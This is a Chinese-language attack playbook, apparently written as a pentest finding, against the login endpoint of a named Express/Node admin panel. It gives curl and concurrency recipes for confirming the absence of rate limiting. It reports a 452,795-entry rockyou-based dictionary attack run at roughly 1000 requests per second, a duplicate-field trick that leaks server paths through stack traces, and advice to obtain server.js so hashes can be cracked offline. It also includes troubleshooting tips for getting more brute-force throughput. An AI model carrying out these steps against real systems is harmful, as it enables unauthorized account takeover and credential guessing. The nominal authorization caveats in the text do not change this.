# Cleerly Admin 登录端点零速率限制（单字段口令门）

## 一、适用条件与前置

- 目标为单页 Express/Node 后台，登录页 `/login`，POST `/login` 只有一个 `password` 表单字段。
- 实例形态：生产 `:443`（部署根 `/root/cleerly/`）与 staging `:8444`（部署根 `/root/cleerly-staging/`），两实例登录页逐字节同源（2213B，md5 `f7control通道68a0d35b1f055dd257d7c7ba432e`）。
- 本机可直连目标端口；**必须 `--noproxy '*'` / `trust_env=False`** —— 走 MitM 代理会改写 500 堆栈，堆栈类证据直接失效。
- 无需任何凭据；无 CSRF token、无验证码、无用户名维度。
- 预算纪律：速率标定用垃圾口令；真字典只在授权范围内跑，命中即停。

## 二、步骤 0：认证门形态（决定性前提）

```bash
curl -sk --noproxy '*' https://<host>/login -o login.html -w '%{http_code} %{size_download}\n'
grep -oiE '<form[^>]*>|<input[^>]*>' login.html
```

```html
<form method="POST" action="/login">
<input class="password" type="password" name="password" placeholder="Password" autofocus autocomplete="current-password">
```

⇒ 只有 `password` 一个字段，无 `username`、无 CSRF、无验证码。这也意味着**不存在"按账号锁号"这个维度**。

## 三、步骤 1：失败基线（唯一成功判据）

```bash
curl -sk --noproxy '*' -D - -X POST -d 'password=zz_probe_9f3a_kx' https://<host>/login
```

```text
HTTP/1.1 302 Found
Content-Type: text/plain; charset=utf-8
Content-Length: 34
Location: /login?err=1
Vary: Accept
（无 Set-Cookie、无 Retry-After）
body md5 = 7b7febc1aaf5286921994a8af8c626a0（8444 侧逐字节相同）
```

**成功判据 = 任何偏离该基线**：302 到别的路径 / 200 / 出现 `Set-Cookie`。三者任一出现即立即停手并复核。

## 四、步骤 2：并发阶梯标定（证明无限速）

每线程复用 `requests.Session`（连接复用），垃圾口令 `zzjunk_<i>_q8w7e6r5t4`：

| conc | 443 req/s | 8444 req/s |
|---|---|---|
| 1 | 58.6 | 57.3 |
| 4 | 215.6 | 216.8 |
| 8 | 363.6 | 391.1 |
| 16 | — | 652.2 |
| 32 | 935.4 | 920.6 |
| 64 | 992.7 | 891.6 |

每一档五元组恒为 `codes={302:n}`、`locs={"/login?err=1":n}`、`setc=[]`、`retry=[]`、`errs=[]`；耗时中位 conc1 16ms → conc64 53~59ms（仅连接排队），`t_max` 始终 <0.24s（无 tarpit）。

## 五、步骤 3：持续压测（证明无累计失败锁定/无退避）

```json
conc=32 连续 3000 发 →
{"n":3000,"rate":974.0,"codes":{"302":3000},"locs":{"/login?err=1":3000},"setc":[],"retry":[],"errs":[]}
```

第 3000 发与第 1 发完全同构，速率不衰减。

## 六、步骤 4：全量弱凭据执行（仅授权内；用作"防护缺失可承载真实吞吐"的量证）

- 字典构成示例（452,795 条）：品牌/运维词 424（品牌名 + 年份 + 常见后缀）、rockyou top-1000 全变异、rockyou 1000-20000 加后缀、rockyou 20000-100000 明文、rockyou_2nd 尾部。
- 双实例并行、每实例 32 线程：

```text
[phase prio] 0.9s   {"443":{"n":424,"dev":0,"err":0},"8444":{"n":424,"dev":0,"err":0}}
[phase main] 392.4s {"443":{"n":202607,"dev":0,"err":0},"8444":{"n":202607,"dev":0,"err":0}}  → 聚合 1029.8 req/s
[补轮]       77.8s  {"443":{"n":33974,"dev":0},"8444":{"n":33974,"dev":0}}                     → 873.5 req/s
```

- 累计 **846,876** 次提交，`HITS.txt` / `HITS2.txt` 零行；判据「任何偏离 302|34B|`Location:/login?err=1` 或出现 Set-Cookie」全程零触发。

## 七、步骤 5：边界矩阵（证明失败不是"参数缺失伪影"）

空字符串 / 缺 `password` 字段 / `" "` / `"\t"` / `"null"` / `"undefined"` / `"0"` / 4096B 与 8192B 超长 / 中文 / CRLF 注入 / `%00` / `password[]=x` / JSON body / 附带 `username` 或 `remember` 字段 → **全部 302 / 34B / `Location: /login?err=1`**，无一分叉。

**唯一例外（附带缺陷，同一实现的第三种触发形态）**：

```bash
curl -sk --noproxy '*' -X POST -d 'password=x&password=y' https://<host>/login
```

- 443 → 500 / 1196B，堆栈 `at Hash.update (node:internal/crypto/hash:140:11)` / `at /root/cleerly/server.js:255:44`
- 8444 → 500 / 1268B，同上位置 `/root/cleerly-staging/server.js:292:44`

成因：form 重复同名字段被 Express/qs 解析成数组 → `Hash.update` 收到 Array。此前记录的 JSON 对象/数组两种形态之外，这是**纯 form-encoded** 形态（不需要 `Content-Type: application/json`）。价值：可反推部署路径与单次 `Hash.update`（非 bcrypt/argon2）；一旦通过任意文件读原语拿到 `server.js`，在线凭据验证可降级为离线对照。

## 八、判据表

| 观测 | 结论 |
|---|---|
| 并发升高时 req/s 线性上升、无 429/Retry-After | 无速率限制 |
| 连续 3000 发后响应仍与第 1 发同构、速率不衰减 | 无累计失败锁定 / 无退避 |
| 全程无锁定、验证码、冻结文案 | 无锁定 |
| 候选口令 302 到非 `/login?err=1`、或 200、或带 Set-Cookie | **命中**（停手） |
| `password=x&password=y` → 500 且回吐 `server.js:<line>` | 入参类型未校验 + 部署路径泄露 |

## 九、影响与边界（如实标注）

- 已证实：认证门对在线口令校验零防护，可稳定承载 ~1000 req/s（双实例并行、每实例 32 线程）不衰减。
- **未取得任何会话**：452,795 个唯一口令零命中 ⇒ 本条定性是"认证端点缺失速率限制/可无限速凭据复用验证"，**不是口令已被攻破，不是控制权证据**。不要写成"后台已接管"。
- 因登录只有 `password` 一个字段、无 username，不存在按账号锁号维度，也**不构成用户枚举 oracle**（这属于防护到位的部分）。
- 危害成立条件是"口令可猜"：一旦命中即接管该 Express 后台；且该实现为单次 `Hash.update`，离线对照成本极低 —— 取得 `server.js` 比继续扩字典更划算。

## 十、证伪条件

1. 任一批次出现 429 / 503 / `Retry-After` → "无限速"不成立。
2. 连续失败后延迟中位漂移 >3 倍 → "无退避"不成立。
3. 出现锁定/验证码/冻结文案 → "无锁定"不成立。
4. 任一候选口令返回 302 到非 `/login?err=1`、或 200、或带 Set-Cookie → 命中。

## 十一、失败时的常见原因

- **拿到 500 但没有堆栈**：走了代理（MitM 改写响应）。改 `--noproxy '*'` 或 `requests(trust_env=False)`。
- **并发上不去**：没有复用连接（每发新建 Session/TCP）；用每线程复用一个 Session。
- **误判成功**：把 302 一律当成功。必须对比 `Location` 与响应体长度（本例 34B）。
- **两实例结论不一致**：8444 的并发拐点比 443 早（约 32 并发即封顶），别用 443 的数值套 8444。